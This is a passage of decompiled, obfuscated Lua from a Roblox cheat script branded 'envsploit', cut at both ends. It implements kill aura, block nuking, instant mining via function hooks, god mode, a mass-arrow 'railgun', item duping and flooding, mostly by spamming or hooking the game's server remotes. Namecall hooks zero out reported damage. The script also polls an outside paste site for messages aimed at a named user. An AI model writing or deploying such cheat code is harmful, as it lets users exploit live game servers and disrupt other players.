	else
		v108 = false
	end

	if not v108 then
		return
	end

	t2.value8:Notify({
		Title = "envsploit",
		Description = "Marker ESP disabled!",
		Time = 3
	})
	game:GetService("Players").LocalPlayer:SetAttribute("MarkerSystem_AdminLocatorEnabled", t2.value29)
end

t1.value20 = {
	Text = "Marker ESP",
	Default = false,
	Callback = t1.value33
}
t1.value23(t1.value18, "XrayToggle", t1.value20)
t2.value30 = false
t2.value31 = true
t2.value32 = true
t2.value33 = true
t2.value34 = true
t2.value35 = 32
t2.value36 = 0
t2.value37 = nil
t2.value38 = nil
t2.value39 = 0
t2.value40 = false
t2.value41 = 0.35
t2.value42 = 18
t2.value43 = 10
t2.value44 = 0.5
t2.value45 = t1.value43
t2.value46 = t1.value36
t2.value47 = nil
t2.value47 = t1.value46

function t2.value48()
	local _, _, v111 = t2.value45()

	if not v111 then
		return nil
	end

	local u112 = nil
	local value35 = t2.value35

	local function v114(p15)
		if not (p15 and t2.value47(p15)) then
			return
		end

		local v115 = t2.value46(p15)

		if not v115 then
			return
		end

		if not ((v111.Position - v115.Position).Magnitude <= value35) then
			return
		end

		u112 = p15
	end

	if t2.value32 then
		local ipairs_ = ipairs
		local value3 = t2.value3

		for _, player in ipairs_(value3.GetPlayers(value3)) do
			local v120 = player ~= t2.value10

			if v120 then
				v120 = player.Character

				if v120 then
					v120 = player.Name ~= "Heyguysimback9999"
				end
			end

			if v120 then
				local KillAuraWhitelist_ = KillAuraWhitelist
				local v122 = false

				if KillAuraWhitelist_ then
					local KillAuraWhitelist_2 = KillAuraWhitelist

					KillAuraWhitelist_ = typeof(KillAuraWhitelist_2) == "table"
				end

				if not (KillAuraWhitelist_ and table.find(KillAuraWhitelist, player.Name) or v122) then
					local v124 = false
					local v125

					if t2.value34 then
						local t5 = { pcall(function()
								return t2.value10:IsFriendsWith(player.UserId)
							end) }

						v125 = t5[2]

						if not t5[1] then
							v125 = v124
						end
					else
						v125 = v124
					end

					if not v125 then
						v114(player.Character)
					end
				end
			end
		end
	end

	if not t2.value33 then
		return u112
	end

	local Entities = workspace:FindFirstChild("Entities")

	if not Entities then
		return u112
	end

	local GetChildren = Entities.GetChildren

	for _, v in ipairs(GetChildren(Entities)) do
		v114(v)
	end

	return u112
end
function t2.value49(p16)
	if t2.value37 == p16 then
		return
	end

	if not t2.value38 then
		if p16 then
			t2.value38 = Instance.new("Highlight")
			t2.value38.Name = "KillAuraTarget"
			t2.value38.Adornee = p16
			t2.value38.FillTransparency = 1
			t2.value38.OutlineTransparency = 0
			t2.value38.Parent = p16
		end

		return
	end

	t2.value38:Destroy()
	t2.value38 = nil

	if p16 then
		t2.value38 = Instance.new("Highlight")
		t2.value38.Name = "KillAuraTarget"
		t2.value38.Adornee = p16
		t2.value38.FillTransparency = 1
		t2.value38.OutlineTransparency = 0
		t2.value38.Parent = p16
	end
end
function t2.value50(p17)
	if not p17 then
		return
	end

	local ViewModelPunch = p17:FindFirstChild("ViewModelPunch")
	local ViewModelEating = p17:FindFirstChild("ViewModelEating")
	local t6 = {}
	local isAnimation

	if ViewModelPunch then
		isAnimation = ViewModelPunch:IsA("Animation")
	else
		isAnimation = ViewModelPunch
	end

	if isAnimation then
		t6[ViewModelPunch.AnimationId] = true
	end

	local isAnimation2

	if ViewModelEating then
		isAnimation2 = ViewModelEating:IsA("Animation")
	else
		isAnimation2 = ViewModelEating
	end

	local Animation

	if not isAnimation2 then
		for _, descendant in ipairs(p17:GetDescendants()) do
			if descendant:IsA("Animator") then
				for _, v in ipairs(descendant.GetPlayingAnimationTracks(descendant)) do
					Animation = v.Animation

					if Animation then
						Animation = t6[v.Animation.AnimationId]
					end

					if Animation then
						v:Stop(0)
					end
				end
			end
		end

		return
	end

	t6[ViewModelEating.AnimationId] = true

	for _, descendant in ipairs(p17:GetDescendants()) do
		if descendant:IsA("Animator") then
			for _, v in ipairs(descendant.GetPlayingAnimationTracks(descendant)) do
				Animation = v.Animation

				if Animation then
					Animation = t6[v.Animation.AnimationId]
				end

				if Animation then
					v:Stop(0)
				end
			end
		end
	end
end

local function v145()
	if not t2.value31 or t2.value40 then
		return
	end

	local v146 = t2.value45()

	if not v146 then
		return
	end

	local v149 = v146.FindFirstChild(v146, "Viewmodel")
	local HumanoidRootPart

	if v149 then
		HumanoidRootPart = v149:FindFirstChild("HumanoidRootPart")
	else
		HumanoidRootPart = v149
	end

	if HumanoidRootPart then
		HumanoidRootPart = HumanoidRootPart:FindFirstChild("ItemArm")
	end

	if not HumanoidRootPart then
		return
	end

	local C0 = HumanoidRootPart.C0
	local cFrame = CFrame.Angles(1.5707963267948966, 0, 1.5707963267948966)

	task.spawn(function()
		local now = tick()

		while tick() - now < t2.value41 and (t2.value30 and HumanoidRootPart.Parent) do
			t2.value50(v149)

			local v154 = (tick() - now) * t2.value42
			local v155 = -math.sin(v154)
			local value43 = t2.value43
			local v157 = v155 * math.rad(value43)

			HumanoidRootPart.C0 = CFrame.new(C0.Position) * cFrame * CFrame.Angles(v157, 0, 0) * CFrame.new(0, t2.value44, 0)
			t2.value5.RenderStepped:Wait()
		end

		if not HumanoidRootPart.Parent then
			return
		end

		HumanoidRootPart.C0 = C0
	end)
end

function t2.value51(p18)
	if not (p18 and t2.value47(p18)) then
		return
	end

	task.spawn(function()
		for _ = 1, t2.value1 do
			pcall(function()
				task.spawn(function()
					game:GetService("ReplicatedStorage").Systems.ActionsSystem.Network.Attack:InvokeServer(p18, 1)
				end)
			end)
		end
	end)
end

local v159 = Combat.AddToggle(Combat, "KillAuraToggle", {
	Text = "Kill Aura",
	Default = false,
	Callback = function(p19)
		t2.value30 = p19

		local v160

		if p19 == true then
			v160 = t2.value2 ~= false
		else
			v160 = false
		end

		if v160 then
			t2.value8:Notify({
				Title = "envsploit",
				Description = "Kill Aura enabled!",
				Time = 3
			})
		else
			local v161

			if p19 == false then
				v161 = t2.value2 ~= false
			else
				v161 = false
			end

			if v161 then
				t2.value8:Notify({
					Title = "envsploit",
					Description = "Kill Aura disabled!",
					Time = 3
				})
			end
		end

		if p19 then
			return
		end

		t2.value49(nil)
	end
})

t1.value45 = 11675785909564
t1.value34 = 9062979309692
t1.value48 = 26796855636158
t1.value34 = "."

local AddKeyPicker2 = v159.AddKeyPicker

t1.value27 = false
t1.value51 = AddKeyPicker2
t1.value49 = {
	Default = "K",
	Mode = "Toggle",
	SyncToggleState = true,
	Text = "Kill Aura",
	NoUI = t1.value27
}
t1.value53 = 20981866358314
t1.value51(v159, "KillAuraKeybind", t1.value49)
t1.value27 = "\162܎V"
t1.value45 = 32247274912424
t1.value50 = { "Weak", "Normal", "Strong [HvH]" }
t1.value41 = "G\160\t\250\27\19"
t1.value44 = 7001786207420
t1.value41 = "zs\194\221e"
t1.value52 = { "Normal" }

local AddDropdown = Combat.AddDropdown

t1.value53 = false
AddDropdown(Combat, "fadgadsdgeas", {
	Values = t1.value50,
	Default = t1.value52,
	Multi = false,
	Text = "Kill Aura Strength",
	Tooltip = "Does what it says",
	DisabledTooltip = "[DISABLED] Does what it says",
	Searchable = false,
	Callback = function(p20)
		if p20 == "Weak" then
			t2.value1 = 5
			print(t2.value1 .. "weak")

			return
		end

		if p20 == "Normal" then
			t2.value1 = 50
			print(t2.value1 .. "normal")

			return
		end

		if p20 ~= "Strong [HvH]" then
			return
		end

		t2.value1 = 250
		print(t2.value1 .. "strong")
	end,
	Disabled = t1.value53,
	Visible = true
})
t1.value51 = "AddToggle"
t1.value27 = 15761948712107
t1.value51 = Combat.AddToggle
t1.value48 = 32836608277434
t1.value41 = 6089171208979
t1.value48 = "!Y\236\150\23\182\179"
t1.value45 = "wz\14s\0182\194\31"

function t1.value34(p21)
	t2.value31 = p21
end

t1.value49 = {
	Text = "Attack Animation",
	Default = true,
	Callback = t1.value34
}
t1.value48 = 22483137276133
t1.value51(Combat, "KillAuraAnimation", t1.value49)
t1.value45 = "@J\17s\132x\199\213"
t1.value34 = 27979712754405
t1.value40 = 17160146640694
t1.value41 = 33976900074957
t1.value34 = "\0RH^\219x\2\1387W\130\172:~"
t1.value38 = 22029819897874
t1.value51 = "AddToggle"
t1.value27 = 5465413028337
t1.value48 = "\155\252\2383O&\208"
t1.value51 = Combat.AddToggle

function t1.value34(p22)
	t2.value32 = p22
end

local value49 = {
	Text = "Target Players",
	Default = true,
	Callback = t1.value34
}

t1.value48 = 12878463326061
t1.value49 = value49
t1.value51(Combat, "KillAuraPlayers", t1.value49)
t1.value40 = 10305119523518
t1.value34 = 31039802882166
t1.value51 = "AddToggle"
t1.value45 = "\151\164g\150\rֹ\137"
t1.value51 = Combat.AddToggle
t1.value48 = "\134{\193\225\134\241\158"
t1.value53 = 6200851024711

function t1.value34(p23)
	t2.value33 = p23
end

local value492 = {
	Text = "Target Entities",
	Default = true,
	Callback = t1.value34
}

t1.value44 = 9931976856080
t1.value49 = value492
t1.value51(Combat, "KillAuraEntities", t1.value49)
Combat:AddDivider()
t1.value45 = "\240\29\151v\0189J\229"
t1.value40 = 16740922367603

function t1.value34(p24)
	t2.value34 = p24
end

local value493 = {
	Text = "Ignore Friends",
	Default = true,
	Callback = t1.value34
}
local AddToggle3 = Combat.AddToggle

t1.value49 = value493
t1.value41 = "Y˖t4O\169"
t1.value51 = AddToggle3
t1.value45 = 32529342200619
t1.value51(Combat, "KillAuraIgnoreFriends", t1.value49)
t1.value40 = "\138Ǐ\216\252X\179\r/\159\7\154\233\206\228wW"
t1.value48 = 25285823311358
t2.value52 = {}
t1.value27 = "\2U/`\250"
t1.value34 = "a\157\17\193;\171"
t1.value52 = {}
t1.value51 = Combat.AddDropdown

function t1.value53(_) end

t1.value51 = t1.value51(Combat, "killaurawhitelist", {
	Values = t1.value52,
	Default = {},
	Multi = true,
	Text = "Whitelist Players",
	Tooltip = "Players selected here will NOT be attacked by Kill Aura.",
	DisabledTooltip = "[DISABLED] Players selected here will NOT be attacked by Kill Aura.",
	Searchable = true,
	Callback = t1.value53,
	Disabled = false,
	Visible = true
})
t2.value53 = t1.value51

function t1.value50()
	local ipairs_ = ipairs
	local value3 = t2.value3
	local t7 = {}

	for _, player in ipairs_(value3.GetPlayers(value3)) do
		if player ~= t2.value10 then
			local Name = player.Name

			table.insert(t7, Name)
		end
	end

	table.sort(t7)
	t2.value53:SetValues(t7)
end

t2.value54 = t1.value50
t2.value54()
t1.value50 = t2.value3.PlayerAdded

function t1.value52()
	task.wait(0.5)
	t2.value54()
end

t1.value48 = "C_\151I\f]\162\141\158y\195\14\6\t"
t1.value39 = "Connect"
t1.value39 = t1.value50.Connect
t1.value41 = 21611180943183
t1.value39(t1.value50, t1.value52)
t2.value3.PlayerRemoving:Connect(function()
	t2.value54()
end)
t1.value38 = "f \206\204\n\193\157f"
t1.value48 = 2482502599812
t1.value50 = "AddSlider"
t1.value48 = 32
t1.value50 = Combat.AddSlider
t1.value45 = 1

function t1.value53(p25)
	t2.value35 = p25
end

t1.value52 = {
	Text = "Attack Range",
	Default = t1.value48,
	Min = t1.value45,
	Max = 32,
	Rounding = 0,
	Suffix = " studs",
	Callback = t1.value53
}
t1.value48 = 15194142841763
t1.value45 = 28636689576982
t1.value50(Combat, "KillAuraRange", t1.value52)
t1.value45 = 0
t1.value53 = 18420720836993
t1.value50 = Combat.AddSlider

function t1.value53(p26)
	t2.value36 = p26
end

t1.value50(Combat, "KillAuraDelay", {
	Text = "Attack Delay",
	Default = 0,
	Min = t1.value45,
	Max = 2,
	Rounding = 2,
	Suffix = " sec",
	Callback = t1.value53
})
t1.value50 = "AddLabel"
t1.value40 = "task"
t1.value45 = 31290991311083
t1.value50 = Combat.AddLabel
t1.value41 = "\232\1\208bY"
t1.value50 = t1.value50(Combat, "Target: none")
t2.value55 = t1.value50
t1.value50 = task.spawn
t1.value41 = 24583778512055
t1.value45 = 23992988068772
t1.value44 = 26475490684968
t1.value38 = 6652084505625
t1.value50(function()
	while task.wait(t2.value36) do
		if t2.value30 then
			local v174 = t2.value48()

			t2.value49(v174)

			if v174 then
				t2.value55:SetText("Target: " .. v174.Name)

				local now = tick()

				if now - t2.value39 >= t2.value36 then
					t2.value39 = now
					t2.value51(v174)
					v145()
				end
			else
				t2.value55:SetText("Target: none")
			end
		else
			t2.value49(nil)
			t2.value55:SetText("Target: none")
		end
	end
end)
t1.value50 = "AddButton"
t1.value41 = "\184m\'\221\2281\173\238\157\231\29"
Exploits:AddButton("Dupe", function()
	t2.value19()
end):AddKeyPicker("DupeKeybind", {
	Default = "V",
	Mode = "Press",
	Text = "Dupe",
	NoUI = false
})
t1.value44 = "\f\226r\18965N\204"

local nukerRadius = 1

Exploits:AddSlider("NukerRadius", {
	Text = "Nuker Radius",
	Default = 1,
	Min = 1,
	Max = 25,
	Rounding = 0,
	Suffix = " blocks",
	Callback = function(value)
		nukerRadius = value
	end
})

function t1.value27(p27)
	if p27 then
		t2.value8:Notify({
			Title = "envsploit",
			Description = "Nuker enabled!",
			Time = 3
		})
		task.spawn(function()
			local Players = game:GetService("Players")
			local game_ = game
			local v178 = game_.GetService(game_, "ReplicatedStorage")
			local Coordinates = require(v178.Libs.Coordinates)
			local BlocksSystem = require(v178.Systems.BlocksSystem)
			local BlockState = require(v178.Libs.BlockState)
			local HotbarState = require(v178.Client.States.HotbarState)
			local Break = v178.Systems.ActionsSystem.Network.Break

			while true do
				if not t2.value9.nukertoggle.Value then
					return
				end

				local Character = Players.LocalPlayer.Character
				local HumanoidRootPart = Character and Character:FindFirstChild("HumanoidRootPart")

				if HumanoidRootPart then
					local n2 = nukerRadius
					local v188 = Coordinates.coordinatesFromWorkspaceVector3(HumanoidRootPart.Position - Vector3.new(0, 2, 0))
					local t8 = {}
					local n3 = nukerRadius
					local n4 = 9

					local function v192()
						n4 = HotbarState.getCurrentHotbarSlot()
					end

					pcall(v192)

					local v193 = n3 < 0
					local v194 = -n2 - n3
					local v195 = n2
					local v196 = n4

					while true do
						local v197 = n3 + v194
						local v199 = not v193

						if v199 then
							v199 = v197 <= n2
						end

						if (not v193 or n2 > v197) and not v199 then
							break
						end

						v194 = v197

						for i = -v195, v195 do
							local _ = i

							for i2 = -v195, v195 do
								local vector3 = Vector3.new(v188.X + v197, v188.Y + i, v188.Z + i2)
								local v203 = BlocksSystem.getBlockState(vector3)
								local v204 = BlockState.getBlockId(v203)
								local v205

								if v204 then
									v205 = v204 ~= 0
								else
									v205 = v204
								end

								if v205 then
									table.insert(t8, {
										coords = vector3,
										blockId = v204
									})
								end
							end
						end
					end

					for _, v in ipairs(t8) do
						task.spawn(function()
							local coords = v.coords
							local v209 = Break
							local v210 = Coordinates.regionNameFromCoordinates(coords)
							local v211 = Coordinates.chunkNameFromCoordinates(coords)
							local v212 = Coordinates

							v209.InvokeServer(v209, v210, v211, v212.blockNameFromCoordinates(coords), v.blockId, v196)
						end)
					end
				end

				task.wait()
			end
		end)

		return
	end

	if t2.value2 == false then
		return
	end

	t2.value8:Notify({
		Title = "envsploit",
		Description = "Nuker disabled!",
		Time = 3
	})
end

t1.value50 = Exploits.AddToggle
t1.value47 = 28898007905424
t1.value41 = false
t1.value40 = {
	Text = "Nuker",
	Default = t1.value41,
	Callback = t1.value27
}
t1.value45 = 18684054282748
t1.value44 = 25921979035430
t1.value50 = t1.value50(Exploits, "nukertoggle", t1.value40)
t1.value50:AddKeyPicker("NukerKeybind", {
	Default = "N",
	Mode = "Toggle",
	SyncToggleState = true,
	Text = "Nuker",
	NoUI = false
})
t1.value50 = require
t1.value48 = game.ReplicatedStorage.Systems
t1.value53 = 32488572238616
t1.value44 = 24919769591124
t1.value34 = t1.value48.ItemsSystem
t1.value47 = 17852886458489
t1.value27 = "\191\158\178\175<\1379\167\194\t\242ʣT*"
t1.value52 = t1.value50(t1.value34.Libs.GetBreakingTime)
t1.value47 = 16447669198315
t1.value50 = false
t2.value56 = t1.value50
t2.value57 = clonefunction(t1.value52)

function t1.value48(...)
	return t2.value56 and 0 or t2.value57(...)
end

hookfunction(t1.value52, t1.value48)

local AddToggle4 = Exploits.AddToggle

function t1.value44(p28)
	t2.value56 = (p28 == true)

	local v214

	if p28 == true then
		v214 = t2.value2 ~= false
	else
		v214 = false
	end

	if v214 then
		t2.value8:Notify({
			Title = "envsploit",
			Description = "Instant Mine enabled!",
			Time = 3
		})

		return
	end

	local v215

	if p28 == false then
		v215 = t2.value2 ~= false
	else
		v215 = false
	end

	if not v215 then
		return
	end

	t2.value8:Notify({
		Title = "envsploit",
		Description = "Instant Mine disabled!",
		Time = 3
	})
end

AddToggle4(Exploits, "instaminetoggle", {
	Text = "Instant Mine",
	Default = false,
	Callback = t1.value44
})
t2.value58 = false
Exploits.AddToggle(Exploits, "fgagdf", {
	Text = "Hide Nametag",
	Default = false,
	Callback = function(p29)
		t2.value58 = p29

		local v216

		if p29 == true then
			v216 = t2.value2 ~= false
		else
			v216 = false
		end

		if v216 then
			t2.value8:Notify({
				Title = "envsploit",
				Description = "Hide Nametag enabled!",
				Time = 3
			})
			task.spawn(function()
				local function v217()
					local Network = game:GetService("Players").LocalPlayer.Character.Network

					while t2.value58 do
						Network:FireServer("sneaking", true)
						task.wait(0.1)
					end
				end

				pcall(v217)
			end)

			return
		end

		local v219

		if p29 == false then
			v219 = t2.value2 ~= false
		else
			v219 = false
		end

		if not v219 then
			return
		end

		local value82 = t2.value8

		value82.Notify(value82, {
			Title = "envsploit",
			Description = "Hide Nametag disabled!",
			Time = 3
		})
		game:GetService("Players").LocalPlayer.Character.Network:FireServer("sneaking", false)
	end
})
t2.value59 = nil
t2.value60 = nil
Exploits.AddDropdown(Exploits, "godmode6778787878", {
	Values = { "Normal (LESS LAG/POWER)", "HvH (MORE LAG/POWER)" },
	Default = "Normal (LESS LAG/POWER)",
	Text = "God Mode Mode",
	Callback = function(p30)
		if p30.lower(p30):find("normal") then
			t2.value60 = 0.05

			return
		end

		if not p30:lower():find("hvh") then
			return
		end

		t2.value60 = 0
	end
})
t1.value38 = 23514614819525

local AddToggle5 = Exploits.AddToggle

function t1.value38(p31)
	local v222

	if p31 == true then
		v222 = t2.value2 ~= false
	else
		v222 = false
	end

	if v222 then
		t2.value8:Notify({
			Title = "envsploit",
			Description = "God Mode enabled!",
			Time = 3
		})
	else
		local v223

		if p31 == false then
			v223 = t2.value2 ~= false
		else
			v223 = false
		end

		if not v223 then
			t2.value59 = p31

			return
		end

		t2.value8:Notify({
			Title = "envsploit",
			Description = "God Mode disabled!",
			Time = 3
		})
	end

	t2.value59 = p31
end

AddToggle5(Exploits, "godmode84585485485858", {
	Text = "God Mode",
	Default = false,
	Callback = t1.value38
})
t1.value38 = "\167\197&\136\214\5\188"

function t1.value27()
	local game_ = game
	local v225 = game_.GetService(game_, "Players")
	local ReplicatedStorage2 = game:GetService("ReplicatedStorage")
	local LocalPlayer = v225.LocalPlayer
	local Network = ReplicatedStorage2.Systems.LiquidsSystem.Network
	local InventoryState = require(ReplicatedStorage2.Client.States.InventoryState)
	local Coordinates = require(ReplicatedStorage2.Libs.Coordinates)
	local BucketPlace = Network.BucketPlace
	local BucketFill = Network.BucketFill
	local v233 = (function()
		local v234 = InventoryState.getState()
		local predictedInventories, v236, id

		if v234 then
			predictedInventories = v234.predictedInventories

			if predictedInventories then
			elseif predictedInventories then
				for k, predictedInventory in pairs(predictedInventories) do
					v236 = type(predictedInventory) == "table"

					if v236 then
						id = predictedInventory.id
						v236 = tonumber(id) == 596
					end

					if v236 then
						return tonumber(k)
					end
				end

				return nil
			else
				return nil
			end

			predictedInventories = v234.predictedInventories.Player
		else
			predictedInventories = v234
		end

		if predictedInventories then
			for k, predictedInventory in pairs(predictedInventories) do
				v236 = type(predictedInventory) == "table"

				if v236 then
					id = predictedInventory.id
					v236 = tonumber(id) == 596
				end

				if v236 then
					return tonumber(k)
				end
			end

			return nil
		else
			return nil
		end
	end)()

	if v233 then
		local HumanoidRootPart = (LocalPlayer.Character or LocalPlayer.CharacterAdded:Wait()):WaitForChild("HumanoidRootPart")
		local v243 = Coordinates.coordinatesFromWorkspaceVector3(HumanoidRootPart.Position) + Vector3.new(0, 15, 0)
		local v244, v245, v246 = Coordinates.getNamesFromCoordinates(v243)

		BucketPlace:InvokeServer(v244, v245, v246, v233)
		BucketFill.InvokeServer(BucketFill, v244, v245, v246, v233)
		t2.value8:Notify({
			Title = "envsploit Flood",
			Description = "Sent packet to use Water Bucket! Look above you :)",
			Time = 1
		})
	else
		t2.value8:Notify({
			Title = "envsploit Flood",
			Description = "You don\'t have a water bucket in your inventory!",
			Time = 2
		})
	end
end

local Flood = Exploits:AddButton("Flood", t1.value27)

t1.value53 = 18160011419912
t1.value45 = "AddKeyPicker"
Flood:AddKeyPicker("FloodKeybind", {
	Default = "G",
	Mode = "Press",
	SyncToggleState = true,
	Text = "Flood",
	NoUI = false
})
t1.value45 = task
t1.value53 = "\0ѩ\249\186\178\145"
t1.value45.spawn(function()
	while task.wait() do
		if t2.value59 == true then
			for i = 1, 9 do
				task.spawn(function()
					local function v249()
						game:GetService("ReplicatedStorage"):WaitForChild("Systems"):WaitForChild("ActionsSystem"):WaitForChild("Network"):WaitForChild("Consume"):InvokeServer(i)
					end

					pcall(v249)
					task.wait(t2.value60)
				end)
			end
		end
	end
end)
Exploits:AddDivider()
t2.value61 = 64
t1.value27 = Exploits.AddInput
t1.value27(Exploits, "RailgunAmount", {
	Default = "64",
	Numeric = true,
	Finished = false,
	ClearTextOnFocus = true,
	Text = "Railgun Amount",
	Tooltip = "How many times the railgun will fire per click",
	Placeholder = "64",
	Callback = function(p32)
		t2.value61 = tonumber(p32) or 64
	end
})
t2.value62 = nil

function t1.value47()
	local v250 = require(t2.value6.Client.States.InventoryState).getState()
	local predictedInventories, v252, id

	if v250 then
		predictedInventories = v250.predictedInventories

		if predictedInventories then
		elseif predictedInventories then
			for k, predictedInventory in pairs(predictedInventories) do
				v252 = type(predictedInventory) == "table"

				if v252 then
					id = predictedInventory.id
					v252 = tonumber(id) == 525
				end

				if v252 then
					return tonumber(k)
				end
			end

			return nil
		else
			return nil
		end

		predictedInventories = v250.predictedInventories.Player
	else
		predictedInventories = v250
	end

	if predictedInventories then
		for k, predictedInventory in pairs(predictedInventories) do
			v252 = type(predictedInventory) == "table"

			if v252 then
				id = predictedInventory.id
				v252 = tonumber(id) == 525
			end

			if v252 then
				return tonumber(k)
			end
		end

		return nil
	else
		return nil
	end
end

t2.value62 = t1.value47

function t2.value63()
	local Character = t2.value10.Character

	if not Character then
		return
	end

	if not Character:FindFirstChild("HumanoidRootPart") then
		return
	end

	local v259 = t2.value62()

	if not v259 then
		t2.value8:Notify({
			Title = "envsploit",
			Description = "You have no bow in your inventory :(",
			Time = 1
		})

		return
	end

	local Network = t2.value6.Systems.ItemsSystem.ItemsSpecialFunctions.Network

	for _ = 1, t2.value61 do
		task.spawn(function()
			local function v262()
				Network:InvokeServer(v259, workspace.CurrentCamera.CFrame)
			end

			pcall(v262)
			pcall(function()
				Network:FireServer(v259, workspace.CurrentCamera.CFrame)
			end)

			local function v263()
				Network:FireServer(v259, workspace.CurrentCamera.CFrame)
			end

			pcall(v263)
		end)
	end

	local value82 = t2.value8

	value82.Notify(value82, {
		Title = "envsploit",
		Description = "Railgun launched",
		t2.value61 .. " arrows.",
		Time = 2
	})
end
function t1.value53()
	t2.value63()
end

local AddButton = Exploits.AddButton

t1.value44 = {
	Text = "Railgun",
	Func = t1.value53,
	DoubleClick = false,
	Tooltip = "Fires a burst of arrows where you are looking"
}
AddButton(Exploits, t1.value44):AddKeyPicker("Railgunkeybind", {
	Default = "B",
	Mode = "Press",
	Text = "Railgun",
	NoUI = false
})
t1.value44 = t1.value8.Main:AddRightGroupbox("Device", "smartphone")
t1.value53 = t1.value1

local _ = t1.value1

t1.value38 = t1.value7

if t1.value7 then
	t1.value38 = "Device: Mobile"
end

local value38 = t1.value38

t1.value1 = t1.value53

local v268 = not t1.value38 and "Device: PC" or value38

t1.value44:AddLabel(v268)

local Owner = t1.value8.Credits:AddLeftGroupbox("Owner", "crown")

Owner:AddImage("Avatar", {
	Image = "rbxassetid://80051609946455",
	Height = 250
})
Owner:AddLabel("name: env\n\nowner?? i meannn.. ENVsploit?\nbasically everything", true)

local Menu = t1.value8["UI Settings"]:AddLeftGroupbox("Menu", "wrench")
local t9 = {
	Default = t2.value8.KeybindFrame.Visible,
	Text = "Open Keybind Menu",
	Callback = function(p33)
		t2.value8.KeybindFrame.Visible = p33
	end
}

Menu.AddToggle(Menu, "KeybindMenuOpen", t9)

local t10 = {
	Text = "Custom Cursor",
	Default = t2.value8.ShowCustomCursor,
	Callback = function(p34)
		t2.value8.ShowCustomCursor = p34
	end
}

Menu.AddToggle(Menu, "ShowCustomCursor", t10)
Menu.AddDropdown(Menu, "NotificationSide", {
	Values = { "Left", "Right" },
	Default = "Right",
	Text = "Notification Side",
	Callback = function(p35)
		t2.value8:SetNotifySide(p35)
	end
})
Menu.AddDropdown(Menu, "DPIDropdown", {
	Values = {
		"50%",
		"75%",
		"100%",
		"125%",
		"150%",
		"175%",
		"200%"
	},
	Default = "100%",
	Text = "DPI Scale",
	Callback = function(p36)
		local v273 = nil

		local function v274()
			local v275 = v273
			local v276 = tonumber(v275:gsub("%%", ""))

			t2.value8:SetDPIScale(v276)
		end

		v273 = p36
		pcall(v274)
	end
})

local t11 = {
	Text = "Corner Radius",
	Default = t2.value8.CornerRadius,
	Min = 0,
	Max = 20,
	Rounding = 0,
	Callback = function(p37)
		t2.value20:SetCornerRadius(p37)
	end
}

Menu.AddSlider(Menu, "UICornerSlider", t11)
Menu:AddDivider()
Menu:AddLabel("Menu bind"):AddKeyPicker("MenuKeybind", {
	Default = "RightShift",
	NoUI = true,
	Text = "Menu keybind"
})
Menu:AddButton("Unload", function()
	t2.value8:Unload()
end)

local value82 = t2.value8

function t1.value53()
	for _, toggle in pairs(t2.value8.Toggles) do
		if toggle.Value == true then
			toggle:SetValue(false)
		end
	end
end

value82:OnUnload(t1.value53)
t2.value8.ToggleKeybind = t1.value5.MenuKeybind
t1.value3:SetLibrary(t2.value8)
t1.value4:SetLibrary(t2.value8)
t1.value4:IgnoreThemeSettings()
t1.value4:SetIgnoreIndexes({ "MenuKeybind" })
t1.value3:SetFolder("MyScriptHub")
t1.value4:SetFolder("MyScriptHub/specific-game")
t1.value4:SetSubFolder("specific-place")
t1.value4:BuildConfigSection(t1.value8["UI Settings"])
t1.value38 = t1.value8["UI Settings"]
t1.value3:ApplyToTab(t1.value38)
t1.value4:LoadAutoloadConfig()

local CharacterAdded = t2.value10.CharacterAdded

function t1.value53()
	task.wait(1)

	if not t2.value11 then
		return
	end

	t2.value18(true)
end

CharacterAdded:Connect(t1.value53)

if t2.value7 then
	local v282 = nil

	local function v283(p38, ...)
		local t12 = { ... }
		local v285 = getnamecallmethod()
		local v286 = not checkcaller()
		local v287

		if v286 then
		elseif v286 then
			v287 = t12[1]
			t12[1] = 0

			return v282(p38, unpack(t12))
		else
			return v282(p38, ...)
		end

		v286 = t2.value21

		if v286 then
		elseif v286 then
			v287 = t12[1]
			t12[1] = 0

			return v282(p38, unpack(t12))
		else
			return v282(p38, ...)
		end

		if p38 == t2.value7 then
			v286 = v285 == "FireServer"
		else
			v286 = false
		end

		if v286 then
			v287 = t12[1]
			t12[1] = 0

			return v282(p38, unpack(t12))
		else
			return v282(p38, ...)
		end
	end

	v282 = hookmetamethod(game, "__namecall", newcclosure(v283))
end

t1.value38 = game:GetService("ReplicatedStorage").Systems.CombatSystem.Network:FindFirstChild("DrownDamage")

if t1.value38 then
	local v288 = nil

	v288 = hookmetamethod(game, "__namecall", newcclosure(function(p39, ...)
		local t13 = { ... }
		local v290 = getnamecallmethod()
		local v291 = not checkcaller()

		if v291 then
		elseif v291 then
			t13[1] = 0

			return v288(p39, unpack(t13))
		else
			return v288(p39, ...)
		end

		v291 = t2.value22

		if v291 then
		elseif v291 then
			t13[1] = 0

			return v288(p39, unpack(t13))
		else
			return v288(p39, ...)
		end

		if p39 == game:GetService("ReplicatedStorage").Systems.CombatSystem.Network:FindFirstChild("DrownDamage") then
			v291 = v290 == "FireServer"
		else
			v291 = false
		end

		if v291 then
			t13[1] = 0

			return v288(p39, unpack(t13))
		else
			return v288(p39, ...)
		end
	end))
end

task.wait(0.3)
t2.value2 = true

local Players = game:GetService("Players")

t2.value64 = game:GetService("SoundService")
t2.value65 = game:GetService("StarterGui")
t2.value66 = Players.LocalPlayer
t2.value67 = "YTjhp0Vl"
t2.value68 = "rbxassetid://137957059235157"
t2.value69 = nil
game:GetService("Players").PlayerAdded:Connect(function(player)
	local value83 = t2.value8
	local DisplayName = player.DisplayName
	local Name = player.Name

	value83.Notify(value83, {
		Title = "envsploit",
		Description = DisplayName .. " (@" .. Name .. ") joined the game",
		Time = 3
	})
end)
game:GetService("Players").PlayerRemoved:Connect(function(p40)
	local value83 = t2.value8
	local t14 = {
		Title = "envsploit",
		Description = p40.DisplayName .. " (@" .. p40.Name .. ") left the game",
		Time = 3
	}

	value83.Notify(value83, t14)
end)

local function v298()
	local ok, result = pcall(function()
		local game_ = game
		local value67 = t2.value67
		local time = os.time

		return game_:HttpGet("https://pastefy.app/" .. value67 .. "/raw?t=" .. tostring(time()))
	end)

	if not ok or type(result) ~= "string" then
		return
	end

	local t15 = {}

	for match in result:gmatch("[^\r\n]+") do
		table.insert(t15, match)
	end

	local v306 = t15[1]
	local v307 = t15[2]
	local v308 = t15[3]

	if not (v306 and v307) then
		return
	end

	if v306:lower() ~= t2.value66.Name:lower() then
		return
	end

	if v307 == t2.value69 then
		return
	end

	t2.value65:SetCore("SendNotification", {
		Title = "Notification",
		Text = v307,
		Duration = 5
	})

	local Sound = Instance.new("Sound")

	Sound.SoundId = t2.value68
	Sound.Volume = 1
